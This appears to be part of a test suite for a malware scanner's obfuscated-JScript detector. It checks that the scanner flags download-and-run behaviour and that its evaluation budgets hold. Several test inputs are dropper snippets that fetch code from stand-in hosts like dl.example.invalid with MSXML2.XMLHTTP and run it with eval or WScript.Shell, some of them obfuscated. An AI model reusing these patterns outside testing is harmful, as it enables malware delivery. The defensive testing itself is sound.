  const file2 = 'var a = "' + b64(loopy) + '";\nvar b = "' + b64(next) + '";\n';
  const off2 = await scanAs(file2, false), on2 = await scanAs(file2, true);
  assert.ok(new Set(off2.urls).has('http://payload.example.invalid/x'), off2.urls.join(' '));
  assert.deepEqual(on2.left, off2.left);
  assert.deepEqual(lacks(on2.encs, off2.encs), []);
  for (const u of off2.urls) assert.ok(new Set(on2.urls).has(u), u);
  // (One the first's result keeps, on its own, is not: its strings are
  // read as without the second.)
  assert.equal(d0._findJScriptObfuscationCandidates(loopy.replace('for (var i = 0; i < 2; i++) { ', '{ '), { formatTag: 'js' })[0].own, false);
  // A note of the second evaluation takes no place among the file's
  // eight, and the second's own are two at most.
  const d = new L.EncodedContentDetector();
  for (let i = 0; i < 3; i++) d._scriptEvalNote('js', 'second ' + i, '', true);
  for (let i = 0; i < 9; i++) d._scriptEvalNote('js', 'first ' + i, '');
  const notes = plain(d._scriptEvalBudget().notes);
  assert.equal(notes.filter(n => n.second).length, 2);
  assert.equal(notes.filter(n => !n.second).length, 8);
});

test('two evaluations: a script whose first evaluation stops and reveals nothing is noted as without the second, which makes its finding', async () => {
  // The answer is run, then a loop the first evaluation cannot follow
  // spends the file's steps: without the second evaluation there is no
  // finding and a note of the stop; with it, the finding the second's
  // statement makes, and the same note. The finding is the second's
  // alone: its layers have the second's room, not the file's.
  const src = HOST2 + XHR + 'eval(x.responseText);\neval("var z = 1;");\nvar u = WScript.Arguments(0), n = 0; for (;;) { u(n); n++; }';
  const one = async (model) => {
    const d = new L.EncodedContentDetector();
    d._ownScriptEvalBudget = SE.makeBudget({ maxSteps: 30000, ms: 60000 });
    const real = L.JsEval.run;
    L.JsEval.run = (s, b, p, o) => (model ? real(s, b, p, o) : real(s, b, p, Object.assign({}, o, { model: false })).map(x => Object.assign({ effects: [], needs: [], worldMore: { effects: 0, needs: 0, files: 0 }, model: null }, x)));
    let c, f = [];
    try { c = d._findJScriptObfuscationCandidates(src, { formatTag: 'js' }); } finally { L.JsEval.run = real; }
    for (const x of c) f.push(await d._processScriptEvalCandidate(x, src));
    const b = d._ownScriptEvalBudget;
    return { c, f: f.filter(Boolean), first: plain((b.notes || []).filter(n => !n.second)), room: b.layerRoom === undefined ? SE.LAYER_TEXT : b.layerRoom, left: left(b) };
  };
  const off = await one(false), on = await one(true);
  assert.match(String(off.c[0].stopped), /step budget/);
  assert.equal(off.f.length, 0);
  assert.equal(off.first.length, 1);
  assert.match(off.first[0].what, /stopped before the end/);
  assert.equal(on.f.length, 1);
  assert.ok(on.f[0].iocs.some(i => i.type === PATTERN && /^Download and run: /.test(i.url)));
  assert.ok(on.f[0].innerFindings.some(x => x.encoding === 'JScript eval'));
  assert.equal(on.f[0]._asFirst, null);
  assert.deepEqual(on.first, off.first);
  assert.equal(on.room, off.room);
  assert.deepEqual(on.left, off.left);
});

test('two evaluations: any member of WScript, in any case and through an alias, is something of a host: the second runs', async () => {
  const REST = 'x.open("GET", "http://dl.example.invalid/a.txt", false); x.send(); eval(x.responseText);';
  const A = 'the answer to GET http://dl.example.invalid/a.txt is run as code (eval)';
  for (const t of [
    'var x = WScript.createobject("MSXML2.XMLHTTP"); ' + REST,
    'var x = WScript.CREATEOBJECT("MSXML2.XMLHTTP"); ' + REST,
    'var w = this.WScript; var x = w.createObject("MSXML2.XMLHTTP"); ' + REST,
    'var w = WScript, co = "create" + "object"; var x = w[co]("MSXML2.XMLHTTP"); ' + REST,
    'var o = { h: WScript }; var x = o.h["createOBJECT"]("MSXML2.XMLHTTP"); ' + REST,
  ]) {
    const v = run(t);
    assert.equal(v.r.model.skipped, false, t);
    assert.equal(v.r.model.ran, true, t);
    assert.deepEqual(v.said, [A], t);
    // (And the finding has the row.)
    const f = evalFinding(await scan(t));
    assert.ok(f && f.iocs.some(i => i.type === PATTERN && /^Download and run: /.test(i.url)), t);
  }
  // Any member read or called, whatever the model makes of it.
  for (const t of ['WScript.Echo("a");', 'var n = WScript.Name;', 'var v = WScript.version;', 'WScript.Quit(0);', 'var f = WScript.nosuchmember;', 'WScript["sl" + "eep"](10);']) assert.equal(run(t).r.model.ran, true, t);
  // A script that only prints, waits or ends through it gets its second
  // evaluation too; when that ends early the script is quiet, as when
  // its loop is cut short: nothing it shows runs or fetches anything.
  // One that makes an object through it, or shows what runs, says so.
  const noted = (t) => {
    const d = new L.EncodedContentDetector();
    d._ownScriptEvalBudget = SE.makeBudget({ ms: 60000 });
    d._ownScriptEvalBudget.model = { steps: 40, ms: 60000 };
    const c = d._findJScriptObfuscationCandidates(t, { formatTag: 'js' });
    for (const x of c) d._scriptEvalKeepBehaviour(x, Object.assign([], { left: 0 }));
    return { notes: plain(d._ownScriptEvalBudget.notes || []).length, kept: (d._ownScriptEvalBudget.behaviours || []).length };
  };
  const LOOP = 'var n = 0;\nfor (var i = 0; i < 300; i++) { n += i % 7; }\n';
  assert.equal(run(LOOP + 'WScript.Echo("total: " + n);').r.model.light, true);
  assert.equal(run(LOOP + 'WScript.Echo("total: " + n);', { allowance: { steps: 40, ms: 60000 } }).r.model.ran, true);
  assert.deepEqual(noted(LOOP + 'WScript.Echo("total: " + n);\nWScript.Sleep(5); WScript.StdOut.Write("x"); WScript.quit(0);'), { notes: 0, kept: 0 });
  for (const t of [LOOP + 'var o = WScript.createobject("Scripting.Dictionary"); WScript.Echo(n);', LOOP + 'WScript.Echo(WScript.Arguments(0));', LOOP + 'WScript.Echo(n); var sh = "WScript.Shell";']) {
    const v = noted(t);
    assert.equal(v.notes, 1, t);
    assert.equal(v.kept, 1, t);
  }
  // (A member named by a computed string is one too.)
  assert.equal(run(LOOP + 'var k = "create" + "object"; var o = WScript[k]("Scripting.Dictionary");').r.model.light, false);
  assert.equal(run(LOOP + 'var k = "ec" + "ho"; WScript[k](n);').r.model.light, true);
  // A script that names it and reads nothing of it, or meets no host at
  // all, has no second evaluation.
  for (const t of ['var w = WScript; var a = "x" + "y";', 'var s = "WScript.Echo"; var a = s.length;', 'var a = "ht" + "tp://marker.example.invalid/"; document.title = a;']) assert.equal(run(t).r.model.skipped, true, t);
});

test('hostile: many scripts in one file, each second evaluation spending what it is given, spend one allowance between them', async () => {
  const { SCAN } = require('../helpers/hostile-scripts.js');
  for (const name of ['sixteen scripts in Base64, each second evaluation spending its steps', 'sixteen scripts in Base64, each second evaluation spending its time']) {
    const src = SCAN[name].src();
    const d = new L.EncodedContentDetector();
    const real = L.JsEval.run;
    const models = [];
    L.JsEval.run = (s, b, p, o) => { const r = real(s, b, p, o); models.push(r[0].model); return r; };
    const t0 = Date.now();
    try { await d.scan(src, new TextEncoder().encode(src), { fileType: 'js', formatTag: 'js' }); } finally { L.JsEval.run = real; }
    const ms = Date.now() - t0;
    const b = d._finderBudget.scriptEval;
    // Each of them asks for a second evaluation; those that ran took the
    // allowance's steps and time at most between them (a charge and a
    // reading of the clock past the end apart), whatever the file's own
    // budget had left, and the rest say they did not run.
    assert.ok(models.filter(m => m && m.ran).length >= 1, name + ' ' + JSON.stringify(models));
    assert.ok(models.filter(m => m && !m.skipped).length >= 8, name + ' ' + JSON.stringify(models));
    assert.ok(models.some(m => m && m.stopped && (/^not run: the allowance/.test(m.stopped) || /(?:step|time) budget/.test(m.stopped))), name + ' ' + JSON.stringify(models));
    assert.ok(5000000 - b.model.steps <= 5000000 + 70000, name + ' ' + b.model.steps);
    assert.ok(b.away <= 1000 + 1000, name + ' ' + b.away);
    assert.ok(ms < b.ms + 1000 + 3000, name + ' took ' + ms + ' ms');
    assert.ok(b.mem <= b.maxMem, name);
  }
});

test('hostile: a callback stopped at the end of its steps leaves the memory count where one that ends leaves it, and never under what the script holds', () => {
  const T = 'var t = x.responseText;\n';
  const LONG = { ms: 60000 };
  // What a callback's call made is counted as after any call: as much
  // when it is stopped as when it ends.
  const body = 'var a = []; for (var k = 0; k < 100; k++) a.push("' + 'v'.repeat(640) + '" + k);';
  const mk = (tail) => XHR + T + 'for (var i = 0; i < 50; i++) t.split(",").map(function (c) { ' + body + ' ' + tail + ' });';
  const ends = run(mk('return a.length;'), { model: 'only', budget: LONG }), stopped = run(mk('for (;;) k++;'), { model: 'only', budget: LONG });
  assert.equal(stopped.r.stopped, null);
  assert.ok(Math.abs(stopped.b.mem - ends.b.mem) < 4096, stopped.b.mem + ' ' + ends.b.mem);
  // Callbacks stopped inside branches, each having written to an array
  // the script holds: the branches give back what they kept of the
  // arrays when they end, and the count stays at what the script holds
  // (it is never taken off twice).
  const pre = Array.from({ length: 10 }, (_, i) => 'var G' + i + ' = [' + i + ', 2, 3, 4]; while (G' + i + '.length < 60000) G' + i + ' = G' + i + '.concat(G' + i + ');').join('\n') + '\n';
  const probes = Array.from({ length: 10 }, (_, i) => 't.split(",").map(function (c) { G' + i + '[0] = 7; for (;;) c++; });').join(' ');
  const held = run(XHR + T + pre, { model: 'only', budget: LONG }).b.mem;
  for (const depth of [0, 1, 3]) {
    const v = run(XHR + T + pre + 'if (WScript.Arguments.length > 0) { '.repeat(depth) + probes + ' }'.repeat(depth), { model: 'only', budget: LONG });
    assert.equal(v.r.stopped, null, String(depth));
    assert.ok(v.b.mem >= held, depth + ': ' + v.b.mem + ' ' + held);
    assert.ok(v.b.mem <= held + 1048576, depth + ': ' + v.b.mem + ' ' + held);
  }
  // A function's own variable, written by a callback stopped inside it,
  // in a function called many times: the same.
  const fn = 'function F() { var s = ""; t.split(",").map(function (c) { s = "' + 'w'.repeat(4096) + '"; for (;;) c++; }); return 1; }\nfor (var i = 0; i < 100; i++) F();';
  const base = run(XHR + T + 'function F() { var s = ""; return 1; }\nfor (var i = 0; i < 100; i++) F();', { model: 'only', budget: LONG }).b.mem;
  const f = run(XHR + T + fn, { model: 'only', budget: LONG });
  assert.ok(f.b.mem >= base, f.b.mem + ' ' + base);
});

test('a number carries none of the answer out of a container: map(Number), a lost array\'s or object\'s join, toString and items', async () => {
  const T = "var t = x.responseText; var sh = new ActiveXObject('WScript.Shell');\n";
  for (const t of [
    'var nums = t.split(",").map(Number); sh.Run("timeout /t " + nums[0], 0, true);',
    'var nums = t.split(",").map(Number); sh.Run("timeout /t " + nums.join(""), 0, true);',
    'var nums = t.split(",").map(parseInt); sh.Run("timeout /t " + String(nums[0]), 0, true);',
    'var nums = t.split(",").map(Number).slice(1); sh.Run("timeout /t " + nums, 0, true);',
    'var parts = []; parts[WScript.Arguments.length] = parseInt(t, 10); sh.Run("timeout /t " + parts.join(""), 0, true);',
    'var parts = []; parts[WScript.Arguments.length] = parseInt(t, 10); sh.Run("timeout /t " + parts, 0, true);',
    'var parts = []; parts[WScript.Arguments.length] = parseInt(t, 10); sh.Run("timeout /t " + parts.toString(), 0, true);',
    'var parts = []; parts[WScript.Arguments.length] = 1; parts.push(parseInt(t, 10)); sh.Run("timeout /t " + parts.join(""), 0, true);',
    'var parts = []; parts[WScript.Arguments.length] = t.length; sh.Run("timeout /t " + parts[WScript.Arguments.length], 0, true);',
    'var o = {}; o[WScript.Arguments(0)] = parseInt(t, 10); sh.Run("timeout /t " + o[WScript.Arguments(1)], 0, true);',
  ]) {
    assert.deepEqual(run(XHR + T + t).said, [], t);
    const f = evalFinding(await scan(XHR + T + t));
    assert.ok(!f || !f.iocs.some(i => i.type === PATTERN), t);
  }
  // Text in it, or numbers it hands a function that may make characters
  // of them: the answer's content, as before.
  const A = 'the answer to GET http://dl.example.invalid/next is decoded by this script and run as code (eval)';
  assert.deepEqual(run(XHR + T + 'eval(t.split(",").map(Number).map(function (c) { return String.fromCharCode(c); }).join(""));').said, [A]);
  assert.deepEqual(run(XHR + T + 'var o = []; o[WScript.Arguments.length] = t.substr(2); eval(o.join(""));').said, [A]);
  assert.equal(run(XHR + T + 'var o = []; for (var i = 0; i < t.length; i++) o[i + WScript.Arguments.length] = t.charCodeAt(i) ^ 1; eval(o.map(function (c) { return String.fromCharCode(c); }).join(""));').said.length, 1);
});
